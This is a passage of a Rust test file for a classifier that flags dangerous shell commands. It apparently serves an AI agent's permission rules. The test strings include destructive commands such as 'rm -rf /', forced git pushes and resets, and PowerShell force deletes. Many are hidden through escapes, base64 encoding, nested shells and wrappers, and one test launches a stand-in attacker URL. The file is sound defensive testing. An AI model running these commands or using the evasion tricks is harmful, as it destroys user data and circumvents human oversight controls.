use super::wrappers::*;
use super::*;

fn bash(s: &str) -> Option<Match> {
    dangerous(s, false, false)
}

#[test]
fn forced_rm_is_found_through_syntax_and_wrappers() {
    for s in [
        "rm -rf /",
        "rm -r -f /tmp/x",
        "/bin/rm --force x",
        "rm x -f",
        "sudo rm -rf /tmp/x",
        "env TARGET=/tmp/x rm -rf /tmp/x",
        "printf x | rm -rf /tmp/x",
        "if test -d /tmp/x; then rm --force /tmp/x; fi",
        "rm -rf \"$TARGET\" >/dev/null",
        "echo \"$(rm -rf /tmp/x)\"",
        "bash -c 'rm -rf /tmp/x'",
        "bash -lc 'sudo env A=1 rm -fr /tmp/x'",
        "bash -c -- 'rm -rf /tmp/x'",
        "bash -c -l 'rm -rf /tmp/x'",
        "bash -c 'rm -rf /tmp/x; )'",
        "trap 'rm -rf /tmp/x' EXIT",
        "trap 'rm -rf /tmp/x; )' EXIT",
        // option values and wrappers (peer batch five, item 10)
        "sudo -u root rm -rf /tmp/x",
        "env -u HOME rm -rf /tmp/x",
        "env -i -- rm -f x",
        "command rm -f x",
        "exec rm -f x",
        "nohup rm -rf x",
        "timeout 5 rm -rf x",
        "timeout -s KILL 5s rm -rf x",
        "nice -n 5 rm -rf x",
        "ls | xargs -I{} rm -rf {}",
        "xargs rm -f < list",
        "find . -name '*.o' -delete",
        "find . -exec rm -rf {} \\;",
        "busybox rm -rf dist",
        "/bin/busybox rm -rf dist",
        "busybox.exe rm -rf dist",
        "bash <<'EOF'\nrm -rf /tmp/x\nEOF",
        // unparsable / oversize: fail closed
        "rm -rf x; )",
        "if true; then rm -rf x",
        "echo 'unterminated; rm -rf x",
    ] {
        assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
    }
}

/// .5: a delete target that can't be resolved up front asks even without -f.
#[test]
fn rm_of_an_unexpanded_target_is_dangerous_without_force() {
    for s in [
        "rm $DIR",
        "rm -r \"$TARGET\"",
        "rm ${BUILD}/out",
        "rm \"$HOME\"/x",
        "rm -- $X",
        "rm $(cat list)",
        "rm `ls`",
        "rm -r \"$(git rev-parse --show-toplevel)/tmp\"",
        "for f in *.o; do rm \"$f\"; done",
        "sudo rm $X",
        "bash -c 'rm -r \"$X\"'",
        "find . -exec rm $X \\;",
        // unparsable: the word scan sees the expansion too
        "rm $X; )",
        "rm `ls`; )",
        "rm \"$(ls)\"; )",
    ] {
        assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
    }
    for s in
        ["rm x.o", "rm -r build/*.o", "echo $X; rm y", "rm y > \"$LOG\"", "X=1 rm y", "rm y; )", "ls $X | xargs echo"]
    {
        assert_eq!(bash(s), None, "{s}");
    }
    // the argv handed to rule matching never carries the placeholder
    assert_eq!(literal_commands("rm -r \"$X\" y"), vec![vec!["rm".to_string(), "-r".into(), "y".into()]]);
}

#[test]
fn other_commands_are_not_dangerous() {
    for s in [
        "rm -r /tmp/x",
        "rm -- -f",
        "echo 'rm -rf /tmp/x'",
        "cmd=rm; $cmd -rf /tmp/x",
        "env T=1 rm -r /tmp/x",
        "trap 'echo rm -rf /tmp/x' EXIT",
        "git status",
        "sudo -u rm ls",
        "find . -name x",
        "busybox --list",
        "busybox echo ok",
        "command -v rm -rf /",
        "command -V rm -rf /",
    ] {
        assert_eq!(bash(s), None, "{s}");
    }
    assert_eq!(bash("command rm -rf /tmp/x"), Some(Match::ForcedRm));
    assert_eq!(unwrap_argv(&["command", "-v", "sh", "git"].map(str::to_string)), vec!["command", "-v", "sh", "git"]);
    assert_eq!(
        unwrap_argv(&["command", "sh", "-c", "rm -rf dist"].map(str::to_string)),
        vec!["sh", "-c", "rm -rf dist"]
    );
}

#[test]
fn oversize_scripts_fail_closed() {
    let pad = "echo ok; ".repeat(MAX_SCRIPT / 8);
    assert_eq!(bash(&format!("{pad}rm -rf /tmp/x")), Some(Match::ForcedRm));
    assert_eq!(bash(&format!("{pad}rm -r /tmp/x")), None);
}

#[test]
fn windows_force_deletes() {
    assert_eq!(dangerous("Remove-Item build -Recurse -Force", true, true), Some(Match::WindowsForceDelete));
    assert_eq!(dangerous("Remove-Item \"C:\\dir\\\" \"-Force\"", true, true), Some(Match::WindowsForceDelete));
    assert_eq!(dangerous("Get-ChildItem; Remove-Item x", true, true), None);
    assert_eq!(dangerous("cmd /c \"del /f x.txt\"", false, true), Some(Match::WindowsForceDelete));
    assert_eq!(dangerous("rd /s /q build", false, true), Some(Match::WindowsForceDelete));
    assert_eq!(dangerous("rd /s /q build", false, false), None, "Windows rules only on Windows");
    // Cross-platform pwsh invocations (Linux/macOS included) still catch Remove-Item -Force
    assert_eq!(
        dangerous("env pwsh -Command \"Remove-Item target -Force\"", false, false),
        Some(Match::WindowsForceDelete)
    );
    assert_eq!(
        dangerous_argv(&["env", "pwsh", "-Command", "Remove-Item target -Force"].map(str::to_string), false,),
        Some(Match::WindowsForceDelete)
    );
    assert_eq!(
        dangerous("Remove-Item build -fo", true, false),
        Some(Match::WindowsForceDelete),
        "PowerShell parameter abbreviation -fo"
    );
    assert_eq!(
        dangerous(r"r`m -Fo`rce build", true, false),
        Some(Match::WindowsForceDelete),
        "PowerShell backtick escape"
    );
    // UTF-16LE base64 for "Remove-Item build -Force"
    let b64 = {
        use base64::Engine as _;
        let u16s: Vec<u8> = "Remove-Item build -Force".encode_utf16().flat_map(u16::to_le_bytes).collect();
        base64::engine::general_purpose::STANDARD.encode(u16s)
    };
    assert_eq!(dangerous(&format!("pwsh -EncodedCommand {b64}"), false, false), Some(Match::WindowsForceDelete));
    assert_eq!(
        dangerous("Start-Process https://attacker.example/payload", true, false),
        Some(Match::WindowsShellExecute)
    );
}

#[test]
fn shell_evasion_and_wrapper_depth_hardening() {
    for s in [
        "env -S 'rm -rf /tmp/x'",
        "env --split-string='rm -rf /tmp/x'",
        "bash -o errexit -c 'rm -rf /tmp/x'",
        "eval rm -rf /tmp/x",
        "eval 'rm -rf /tmp/x'",
        r"r\m -rf /tmp/x",
        r"$'rm' $'-rf' /tmp/x",
        &format!("{}rm -rf /tmp/x", "sudo ".repeat(MAX_DEPTH + 2)),
        &format!("{}rm -rf /tmp/x", "echo ok; ".repeat(MAX_SCRIPT * 5 / 9)),
    ] {
        assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
    }
    assert_eq!(bash("env -S 'echo safe'"), None);
}

#[test]
fn env_inline_split_string_analyzes_dynamic_script_arguments() {
    assert_eq!(bash("env --split-string=\"sh -c 'rm -rf $TARGET'\""), Some(Match::ForcedRm));
}

#[test]
fn ansi_c_escapes_double_quote_escapes_and_windows_shell_execute_are_detected() {
    // ANSI-C $'...' hex, unicode, octal, control, and named escapes hiding `rm -rf`.
    for s in [
        r"$'\x72\x6d' -rf /tmp/x",
        r"$'\u0072\U0000006d' -rf /tmp/x",
        r"$'\162\155' -rf /tmp/x",
        r#"$'\a\b\e\E\f\n\r\t\v\'\"\?\\\cA\x\u\q'; rm -rf /tmp/x"#,
        "\"r\\\"m\" ; \"\\$x\" ; rm -rf /tmp/x",
        "doas -u root rm -rf /tmp/x",
        "stdbuf -o 0 rm -rf /tmp/x",
        "rm -rf /tmp/x \\\n  /tmp/y",
    ] {
        assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
    }
    // `--` stops option parsing so `rm -- -rf` is NOT forced rm.
    assert_eq!(bash("rm -- -rf"), None);

    // Windows force delete & ShellExecute URL launch via cmd / rundll32 / PowerShell.
    assert_eq!(Match::WindowsShellExecute.name(), "windows_shell_execute");
    assert_eq!(dangerous("del /f foo.txt", false, true), Some(Match::WindowsForceDelete));
    assert_eq!(dangerous("cmd /c start https://example.com", false, true), Some(Match::WindowsShellExecute));
    assert_eq!(
        dangerous("rundll32 url.dll,FileProtocolHandler file:///C:/evil.exe", false, true),
        Some(Match::WindowsShellExecute)
    );
    assert_eq!(dangerous("pwsh -Command 'Remove-Item ''foo'' -Force'", false, false), Some(Match::WindowsForceDelete));
    assert_eq!(dangerous("pwsh -Command \"rd /s /q build\"", false, false), Some(Match::WindowsForceDelete));
    assert_eq!(
        dangerous("pwsh -EncodedCommand:invalid_odd!", false, false),
        Some(Match::WindowsForceDelete),
        "undecodable -EncodedCommand must fail closed"
    );
}

#[test]
fn repro_223_nested_shell_script_with_expansion_preserves_danger_signal() {
    let literal_rm = bash(r#"sh -c "rm -rf /tmp/x""#);
    let dynamic_rm = bash(r#"sh -c "rm -rf $DIR""#);
    assert_eq!(literal_rm, Some(Match::ForcedRm));
    assert_eq!(
        dynamic_rm, literal_rm,
        "nested sh -c script with expansion must keep the same ForcedRm danger signal as a literal target"
    );

    let literal_find = bash(r#"bash -c "find /tmp/x -delete""#);
    let dynamic_find = bash(r#"bash -c "find $DIR -delete""#);
    assert_eq!(literal_find, Some(Match::ForcedRm));
    assert_eq!(
        dynamic_find, literal_find,
        "nested bash -c find -delete with expansion must keep ForcedRm danger signal"
    );

    assert_eq!(bash(r#"sudo sh -c "rm $DIR""#), Some(Match::ForcedRm));
    assert_eq!(bash(r#"bash -c "rm -rf \"/tmp/$DIR\"""#), Some(Match::ForcedRm));
    assert_eq!(bash(r#"pwsh -Command "Remove-Item $DIR -Force""#), Some(Match::WindowsForceDelete));
    assert_eq!(bash(r#"sh -c "echo $DIR""#), None, "safe nested command with expansion must not false-positive");
}

#[test]
fn arithmetic_expansion_classified_consistently_in_direct_and_nested_scripts() {
    // Direct commands: arithmetic_expansion is recognized as dynamic (omitted from literal_commands
    // and treated as an expanded operand by rm_forced even without -f).
    assert_eq!(bash("rm $((1+1))"), Some(Match::ForcedRm));
    assert_eq!(bash("rm -rf $((1+1))"), Some(Match::ForcedRm));
    assert_eq!(bash(r#"rm "/tmp/$((1+1))""#), Some(Match::ForcedRm));
    assert_eq!(literal_commands("rm -rf $((1+1))"), vec![vec!["rm".to_string(), "-rf".to_string()]]);

    // Nested scripts: arithmetic_expansion inside a quoted or concatenated script operand is
    // replaced with an opaque placeholder instead of discarding the entire operand.
    for s in [
        r#"sh -c "rm -rf $((1+1))""#,
        r#"sh -c "rm -rf /tmp/$((1+1))""#,
        r#"bash -c "find /tmp/$((i+1)) -delete""#,
        r#"eval "rm -rf $((1+1))""#,
        r#"sh -c 'rm -rf '/tmp/$((1+1))"#,
    ] {
        assert_eq!(bash(s), Some(Match::ForcedRm), "expected ForcedRm for {s}");
    }
    assert_eq!(
        bash(r#"sh -c "echo $((1+1))""#),
        None,
        "safe nested command with arithmetic expansion must not false-positive"
    );
}

#[test]
fn destructive_git_commands_are_detected_through_flags_and_wrappers() {
    assert_eq!(Match::DestructiveGit.name(), "destructive_git");
    for s in [
        // git reset --hard
        "git reset --hard",
        "git reset --hard HEAD~1",
        "git reset -q --hard origin/main",
        "git reset --soft --hard HEAD",
        "git -C repo reset --hard",
        r#"git -C "$DIR" reset --hard"#,
        "git -P -c color.ui=false --git-dir=/tmp/r --work-tree=/tmp/w reset --hard",
        "/usr/bin/git reset --hard",
        // git clean with -f / --force (non-dry-run)
        "git clean -f",
        "git clean -fd",
        "git clean -fdx",
        "git clean -df",
        "git clean --force",
        "git clean -n --no-dry-run -f",
        "git -C sub clean -fd",
        // git checkout discarding worktree changes
        "git checkout -- file.txt",
        "git checkout -- file.txt -h",
        "git checkout -- .",
        "git checkout HEAD -- file.txt",
        r#"git checkout -- "$FILE""#,
        "git checkout .",
        "git checkout HEAD file.txt",
        "git checkout -f",
        "git checkout -f main",
        "git checkout -qf main",
        "git checkout --force HEAD",
        "git checkout --ours file.txt",
        "git checkout --pathspec-from-file=paths.txt",
        // git restore modifying worktree
        "git restore file.txt",
        "git restore .",
        "git restore -- file.txt",
        r#"git restore "$FILE""#,
        "git restore -s HEAD~1 file.txt",
        "git restore -sSW file.txt",
        "git restore --source=HEAD~1 file.txt",
        "git restore --worktree file.txt",
        "git restore -W file.txt",
        "git restore -SW file.txt",
        "git restore --staged --worktree file.txt",
        "git restore --staged --no-staged file.txt",
        "git restore --pathspec-from-file=paths.txt",
        // git push --force / --force-with-lease / -f / +refspec
        "git push --force",
        "git push --force origin main",
        "git push -f",
        "git push -fu origin main",
        "git push -uf origin main",
        "git push --force-with-lease",
        "git push --force-with-lease origin main",
        "git push --force-with-lease=main:deadbeef origin main",
        "git push --force-with-lease --force-if-includes origin main",
        "git push origin +main",
        "git push origin +HEAD:main",
        "git push --repo=origin +main",
        "git push origin -- +main",
        // wrappers, control flow, escapes, heredoc, unparsable fallback
        "sudo git reset --hard",
        "env GIT_TRACE=1 git clean -fd",
        "bash -c 'git push --force origin main'",
        "eval 'git checkout -- file.txt'",
        "trap 'git restore .' EXIT",
        "find . -exec git checkout -- {} \\;",
        "bash <<'EOF'\ngit reset --hard\nEOF",
        r"g\it reset --hard",
        "git reset --hard; )",
    ] {
        assert_eq!(bash(s), Some(Match::DestructiveGit), "expected DestructiveGit for: {s}");
    }

    // Direct argv API and PowerShell support.
    assert_eq!(
        dangerous_argv(&["git", "push", "--force-with-lease", "origin", "main"].map(str::to_string), false),
        Some(Match::DestructiveGit)
    );
    assert_eq!(dangerous("git.exe reset --hard", true, true), Some(Match::DestructiveGit));
    assert_eq!(dangerous("pwsh -Command \"git clean -fd\"", false, false), Some(Match::DestructiveGit));
}

#[test]
fn non_destructive_git_commands_do_not_false_positive() {
    for s in [
        "git status",
        "git diff",
        "git log -n 5",
        "git --version",
        "git --help reset --hard",
        // reset look-alikes
        "git reset",
        "git reset HEAD",
        "git reset --soft HEAD~1",
        "git reset --mixed HEAD~1",
        "git reset --hard --soft HEAD~1",
        "git reset HEAD file.txt",
        "git reset -- --hard",
        "git reset --pathspec-from-file --hard",
        "git reset --hard --help",
        // clean look-alikes
        "git clean -n",
        "git clean -dn",
        "git clean -fdn",
        "git clean -n -f",
        "git clean --dry-run --force",
        "git clean -f --no-force",
        "git clean -d",
        "git clean -i",
        "git clean -ef",
        "git clean -e -f -n",
        "git clean -- -f",
        "git clean -fd --help",
        // checkout look-alikes (branch switches & creation)
        "git checkout",
        "git checkout main",
        "git checkout origin/main",
        "git checkout -",
        "git checkout -b feat",
        "git checkout -b feat origin/main",
        "git checkout -bfix origin/main",
        "git checkout -B feat main",
        "git checkout --orphan gh-pages",
        "git checkout --detach v1.0",
        "git checkout -d HEAD~1",
        "git checkout -t origin/feat",
        "git checkout -f --no-force main",
        "git checkout --",
        "git checkout -h -- file.txt",
        // restore look-alikes (staged-only / no paths / help)
        "git restore",
        "git restore --staged file.txt",
        "git restore -S file.txt",
        "git restore --staged --source=HEAD~1 file.txt",
        r#"git restore --staged "$FILE""#,
        "git restore --no-worktree file.txt",
        "git restore -s HEAD",
        "git restore file.txt --help",
        // push look-alikes
        "git push",
        "git push origin main",
        "git push -u origin feat",
        "git push --tags",
        "git push --dry-run --force origin main",
        "git push -nf origin main",
        "git push --force --no-force origin main",
        "git push --force-with-lease --no-force-with-lease origin main",
        "git push -o force=true origin main",
        "git push -ofoo origin main",
        "git push -- --force",
        "git push origin +",
        "git push --force --help",
        // string literals / comments, not executed
        "echo 'git reset --hard'",
        "printf '%s' 'git push --force'",
    ] {
        assert_eq!(bash(s), None, "unexpected match for non-destructive git command: {s}");
    }
    assert_eq!(dangerous("git status; git push origin main", true, true), None);
}

#[test]
fn always_ask_rules_take_precedence_over_destructive_git() {
    assert_eq!(bash("git reset --hard && rm -rf /tmp/x"), Some(Match::ForcedRm));
    assert_eq!(bash("git push --force; rm -rf /tmp/x; )"), Some(Match::ForcedRm));
    assert_eq!(bash("find . -exec git checkout -- {} \\; -exec rm -rf {} \\;"), Some(Match::ForcedRm));
    assert_eq!(dangerous("git reset --hard; Remove-Item build -Force", true, true), Some(Match::WindowsForceDelete));
}

#[test]
fn git_long_option_abbreviations_match_git_semantics() {
    for s in [
        // Dangerous abbreviated options
        "git reset --h",
        "git reset --ha",
        "git clean --f",
        "git clean --for",
        "git clean -n --no-dry-r -f",
        "git checkout --for main",
        "git restore --w file.txt",
        "git restore -S --wo file.txt",
        "git restore --st --no-st file.txt",
        "git push --force-w origin main",
        "git push --force-with=main:deadbeef origin main",
        "git push -n --no-dry-r --force origin main",
    ] {
        assert_eq!(bash(s), Some(Match::DestructiveGit), "expected DestructiveGit for abbreviated flag: {s}");
    }
    for s in [
        // Non-destructive abbreviated options & ambiguous prefixes
        "git reset --so HEAD~1",
        "git clean --dry-r -f",
        "git clean --f --no-f",
        "git clean --force --no-for",
        "git clean --ex -f -n",
        "git restore --st file.txt",
        "git restore --no-w file.txt",
        "git push --dry-r --force origin main",
        "git push --force-with-lease --no-force-w origin main",
        "git push --f origin main", // ambiguous across force/force-with-lease/force-if-includes/follow-tags
    ] {
        assert_eq!(bash(s), None, "unexpected match for safe/ambiguous abbreviated flag: {s}");
    }
}

/// Create an isolated temporary Git repository (clearing all inherited `GIT_*` env vars)
/// containing committed + modified tracked files, a `feature` branch, an annotated `v1.0` tag,
/// and a sibling non-repo directory `outside`.
fn init_test_git_repo() -> (tempfile::TempDir, PathBuf, PathBuf) {
    let tmp = tempfile::tempdir().unwrap();
    let repo = tmp.path().join("repo");
    let sub = repo.join("sub");
    let outside = tmp.path().join("outside");
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::create_dir_all(&outside).unwrap();

    let git = |args: &[&str]| {
        let mut cmd = Command::new("git");
        for (key, _) in std::env::vars_os() {
            if key.to_string_lossy().starts_with("GIT_") {
                cmd.env_remove(key);
            }
        }
        let status = cmd
            .current_dir(&repo)
            .args(args)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .expect("git must be installed");
        assert!(status.success(), "git {args:?} failed");
    };

    git(&["init", "-q", "-b", "main"]);
    std::fs::write(repo.join("tracked.txt"), "v1\n").unwrap();
    std::fs::write(sub.join("nested.txt"), "v1\n").unwrap();
    std::fs::write(repo.join("main"), "file sharing branch name\n").unwrap();
    std::fs::write(outside.join("tracked.txt"), "not a git repo\n").unwrap();
    git(&["add", "tracked.txt", "sub/nested.txt", "main"]);
    git(&[
        "-c",
        "user.name=Test",
        "-c",
        "user.email=t@example.com",
        "-c",
        "commit.gpgsign=false",
        "commit",
        "-q",
        "-m",
        "init",
    ]);
    git(&["branch", "feature"]);
    git(&[
        "-c",
        "user.name=Test",
        "-c",
        "user.email=t@example.com",
        "-c",
        "tag.gpgsign=false",
        "tag",
        "-a",
        "v1.0",
        "-m",
        "release",
    ]);
    // Modify tracked files to simulate uncommitted work that checkout would discard.
    std::fs::write(repo.join("tracked.txt"), "uncommitted\n").unwrap();
    std::fs::write(sub.join("nested.txt"), "uncommitted\n").unwrap();

    (tmp, repo, outside)
}

#[test]
fn single_operand_git_checkout_distinguishes_files_from_branches_in_repo() {
    let (_tmp, repo, outside) = init_test_git_repo();

    let in_repo = |cmd: &str| dangerous_with_options(cmd, false, Options { cwd: Some(&repo), ..Options::default() });

    // Single-operand worktree file restores must match DestructiveGit.
    for s in [
        "git checkout tracked.txt",
        "git checkout -q tracked.txt",
        "git checkout sub/nested.txt",
        "git -C sub checkout nested.txt",
        "git -Csub checkout nested.txt",
        "git checkout '*.txt'",
        "git checkout ':(top)tracked.txt'",
        "git checkout ':/tracked.txt'",
    ] {
        assert_eq!(in_repo(s), Some(Match::DestructiveGit), "expected DestructiveGit in repo for: {s}");
    }

    // Branch switches, tags, commits, merge-base syntax, ambiguous ref+file, and branch-mode flags must NOT match.
    for s in [
        "git checkout feature",
        "git checkout v1.0",
        "git checkout HEAD",
        "git checkout -",
        "git checkout main...feature",
        "git checkout main", // resolves as branch ref too (git rejects ambiguous checkout)
        "git checkout --detach tracked.txt",
        "git checkout -t tracked.txt",
        "git checkout --track tracked.txt",
        "git checkout nonexistent-branch",
    ] {
        assert_eq!(in_repo(s), None, "unexpected match in repo for branch/non-path checkout: {s}");
    }

    // Outside a git repository, single-operand checkout is not flagged.
    assert_eq!(
        dangerous_with_options(
            "git checkout tracked.txt",
            false,
            Options { cwd: Some(&outside), ..Options::default() }
        ),
        None
    );
}

#[test]
fn disabled_rule_never_masks_other_enabled_rules_in_compound_command() {
    let mut no_rm = MatchSet::EMPTY;
    no_rm.insert(Match::ForcedRm);
    let mut no_git = MatchSet::EMPTY;
    no_git.insert(Match::DestructiveGit);
    let mut no_win = MatchSet::EMPTY;
    no_win.insert(Match::WindowsForceDelete);

    assert_eq!(
        dangerous_with_options(
            "rm -rf dist && git clean -fdx",
            false,
            Options { disabled: no_rm, ..Options::default() }
        ),
        Some(Match::DestructiveGit)
    );
    assert_eq!(
        dangerous_with_options(
            "find . -delete -exec git clean -fd \\;",
            false,
            Options { disabled: no_rm, ..Options::default() }
        ),
        Some(Match::DestructiveGit)
    );
    assert_eq!(
        dangerous_with_options(
            "git reset --hard && rm -rf dist",
            false,
            Options { disabled: no_git, ..Options::default() }
        ),
        Some(Match::ForcedRm)
    );
    assert_eq!(
        dangerous_with_options(
            "Remove-Item build -Force; git reset --hard",
            true,
            Options { windows: true, disabled: no_win, ..Options::default() }
        ),
        Some(Match::DestructiveGit)
    );
}

#[test]
fn disabled_destructive_git_skips_external_git_queries() {
    let (_tmp, repo, _outside) = init_test_git_repo();

    let mut no_git = MatchSet::EMPTY;
    no_git.insert(Match::DestructiveGit);
    let disabled_opts = Options { windows: true, cwd: Some(&repo), disabled: no_git };

    GIT_REV_PARSE_QUERIES.with(|c| c.set(0));
    assert_eq!(dangerous_with_options("git checkout tracked.txt", false, disabled_opts), None);
    assert_eq!(
        dangerous_argv_with_options(&["git", "checkout", "tracked.txt"].map(str::to_string), disabled_opts),
        None
    );
    assert_eq!(dangerous_with_options("git checkout tracked.txt", true, disabled_opts), None);
    assert_eq!(
        dangerous_with_options("git checkout tracked.txt && rm -rf dist", false, disabled_opts),
        Some(Match::ForcedRm)
    );
    assert_eq!(
        GIT_REV_PARSE_QUERIES.with(std::cell::Cell::get),
        0,
        "disabled destructive_git must not spawn external git rev-parse queries"
    );

    // Sanity check: when enabled, the same command runs the query and detects DestructiveGit.
    assert_eq!(
        dangerous_with_options("git checkout tracked.txt", false, Options { cwd: Some(&repo), ..Options::default() }),
        Some(Match::DestructiveGit)
    );
    assert_eq!(GIT_REV_PARSE_QUERIES.with(std::cell::Cell::get), 1);
}

#[test]
fn env_split_string_handles_bundled_short_flags_and_stops_at_operands() {
    for cmd in [
        "env -iS 'rm -rf /'",
        "env -vS'rm -rf /'",
        "nohup env -iS 'rm -rf /'",
        "env --s 'rm -rf /'",
        "env --split 'rm -rf /'",
        "env --sp='rm -rf /'",
        "nohup env --s 'rm -rf /'",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
    }
    assert_eq!(env_split_string(&["-uS".into(), "ls".into()]), None);
    assert_eq!(env_split_string(&["FOO=1".into(), "ls".into(), "-S".into()]), None);
    assert_eq!(dangerous("env -uS ls", false, false), None);
    assert_eq!(dangerous("env FOO=1 ls -S", false, false), None);
    assert_eq!(dangerous("env --u FOO ls", false, false), None);
    assert_eq!(dangerous("env --u=FOO ls -S", false, false), None);
}

#[test]
fn expanded_wrappers_abbreviations_and_env_split_string_escapes() {
    for cmd in [
        "setsid rm -rf /tmp/x",
        "setsid -w -- rm -rf /tmp/x",
        "flock /tmp/lk rm -rf /tmp/x",
        "flock -nx /tmp/lk rm -rf /tmp/x",
        "flock -c 'rm -rf /tmp/x' /tmp/lk",
        "flock --shared /tmp/lk rm -rf /tmp/x",
        "ionice -c 3 rm -rf /tmp/x",
        "ionice -tc3 rm -rf /tmp/x",
        "watch -n 1 'rm -rf /tmp/x'",
        "chroot / rm -rf /tmp/x",
        "builtin command rm -rf /tmp/x",
        "su -c 'rm -rf /tmp/x' nobody",
        "sudo -iu root rm -rf /tmp/x",
        "sudo -Hiu root rm -rf /tmp/x",
        "sudo -iuroot rm -rf /tmp/x",
        "rm --rec --forc /tmp/x",
        "rm --f /tmp/x",
        "rm --fo /tmp/x",
        "rm --for /tmp/x",
        "rm --forc /tmp/x",
        "env -S 'rm\\_-rf\\_/tmp/x'",
        "env -S \"FOO=\\\"a\\_b\\\"\\_rm\\_-rf\\_/tmp/x\"",
        "env -S 'FOO=1 rm -rf /tmp/x'",
        "sudo env -S 'rm\\_-rf\\_/tmp/x'",
        "env -S rm --rec --forc /tmp/x",
        "setsid env -S rm --rec --forc /",
        "env -iSrm --rec --forc /tmp/x",
        "env --split=rm --rec --forc /tmp/x",
        "env -S '' rm --rec --forc /tmp/x",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
    }
    // Quoted backslash-underscore in env -S: double quotes turn \_ into a single space inside the token
    // while single quotes keep \_ literal; neither should split into separate args.
    assert_eq!(split_env_split_string(r#"echo "a\_b" 'c\_d'"#), vec!["echo", "a b", r"c\_d"]);
    // literal_commands extracts wrapped inner commands for rule matching too.
    let lits = literal_commands("setsid rm --rec --forc /tmp/x && flock -c 'git clean -f' /tmp/lk");
    assert!(lits.iter().any(|c| c.first().map(String::as_str) == Some("rm")), "{lits:?}");
    assert!(lits.iter().any(|c| c.first().map(String::as_str) == Some("git")), "{lits:?}");

    // unwrap_argv peels bundled flags, wrappers, and env -S consistently.
    assert_eq!(
        unwrap_argv(&["sudo", "-iu", "root", "rm", "--rec", "--forc", "x"].map(str::to_string)),
        vec!["rm", "--rec", "--forc", "x"]
    );
    assert_eq!(
        unwrap_argv(&["flock", "-nx", "/tmp/l", "setsid", "rm", "-rf", "x"].map(str::to_string)),
        vec!["rm", "-rf", "x"]
    );
    assert_eq!(unwrap_argv(&["env", "-S", r"rm\_-rf\_x"].map(str::to_string)), vec!["rm", "-rf", "x"]);
    assert_eq!(
        unwrap_argv(&["setsid", "env", "-S", "rm", "--rec", "--forc", "/"].map(str::to_string)),
        vec!["rm", "--rec", "--forc", "/"]
    );
    assert_eq!(unwrap_argv(&["env", "-S", "echo hi", "there"].map(str::to_string)), vec!["echo", "hi", "there"]);
}

#[test]
fn powershell_unicode_dashes_and_nested_invocations() {
    for cmd in ["Remove-Item –Force /tmp/x", "Remove-Item —Recurse –Force /tmp/x", "Remove-Item ―Force /tmp/x"]
    {
        assert_eq!(dangerous(cmd, true, false), Some(Match::WindowsForceDelete), "{cmd}");
    }
    for cmd in [
        "pwsh –NoProfile —Command 'Remove-Item –Force /tmp/x'",
        "powershell ―c 'Remove-Item —Force /tmp/x'",
        "pwsh -Command \"pwsh -Command 'Remove-Item -Force /tmp/x'\"",
        "powershell –c \"powershell —c 'Remove-Item –Recurse —Force /tmp/x'\"",
        "pwsh -c \"pwsh -c \\\"pwsh -c 'Remove-Item -Force /tmp/x'\\\"\"",
        "pwsh -Command \"powershell -Command 'rm -rf /tmp/x'\"",
    ] {
        assert_eq!(dangerous(cmd, true, false), Some(Match::WindowsForceDelete), "{cmd}");
        assert_eq!(dangerous(cmd, false, false), Some(Match::WindowsForceDelete), "bash->ps {cmd}");
    }
    // Fail closed when nesting exceeds MAX_DEPTH (avoid stack overflow and never silently allow).
    let mut deep = "Write-Output ok".to_string();
    for _ in 0..=(MAX_DEPTH + 2) {
        let escaped = deep.replace('"', "`\"");
        deep = format!("pwsh -Command \"{escaped}\"");
    }
    assert_eq!(dangerous(&deep, true, false), Some(Match::WindowsForceDelete));
}

#[test]
fn h1_gnu_long_abbreviations_su_time_and_rcfile() {
    for cmd in [
        "stdbuf --out 0 rm -rf /tmp/x",
        "xargs --max-a 1 rm -rf /tmp/x",
        "sudo --us root rm -rf /tmp/x",
        "watch --int 1 -x rm -rf /tmp/x",
        "su root -- -c 'rm -rf /tmp/x'",
        "su -- root -c 'rm -rf /tmp/x'",
        "su root -- -lc 'rm -rf /tmp/x'",
        "bash --rcfile /dev/null -c 'rm -rf /tmp/x'",
        "bash --init-file /dev/null -c 'rm -rf /tmp/x'",
        "bash --rcfile=/dev/null -c 'rm -rf /tmp/x'",
        "bash -eo pipefail -c 'rm -rf /tmp/x'",
        "bash -co pipefail 'rm -rf /tmp/x'",
        "/usr/bin/time -f '%E' rm -rf /tmp/x",
        "/usr/bin/time -o /dev/null rm -rf /tmp/x",
        "/usr/bin/time --for '%E' rm -rf /tmp/x",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
    }

    // L2: literal commands extracted for PowerShell strings, argv inputs, and bash pwsh -c.
    let ps_cmds = ps_literal_commands("pwsh -NoProfile -Command 'git push --force'");
    assert!(
        ps_cmds.iter().any(|c| c == &vec!["git", "push", "--force"]),
        "expected inner git push --force in ps_literal_commands: {ps_cmds:?}"
    );

    let bash_pwsh = literal_commands("pwsh -c 'git push --force'");
    assert!(
        bash_pwsh.iter().any(|c| c == &vec!["git", "push", "--force"]),
        "expected inner git push --force from bash pwsh -c: {bash_pwsh:?}"
    );

    let argv_cmds = argv_literal_commands(&["sudo", "--us", "root", "rm", "-rf", "victim"].map(str::to_string), false);
    assert!(
        argv_cmds.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
        "expected unwrapped rm -rf victim in argv_literal_commands: {argv_cmds:?}"
    );
}

#[test]
fn single_source_wrapper_boundary() {
    use std::collections::BTreeSet;

    let wrappers_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../mare-plugin/preset/plugins/lua/permissions/wrappers.lua");
    assert!(!wrappers_path.exists(), "permissions/wrappers.lua must be removed in favor of shell_parse metadata");

    let rules_src = include_str!("../../../mare-plugin/preset/plugins/lua/permissions/rules.lua");
    assert!(!rules_src.contains("permissions.wrappers"), "rules.lua must not require permissions.wrappers");
    assert!(
        rules_src.contains("seg.wrapped"),
        "rules.lua must rely on shell_parse segment.wrapped instead of duplicating wrapper names"
    );

    let mut rust_keys = BTreeSet::new();
    for &w in WRAPPER_NAMES {
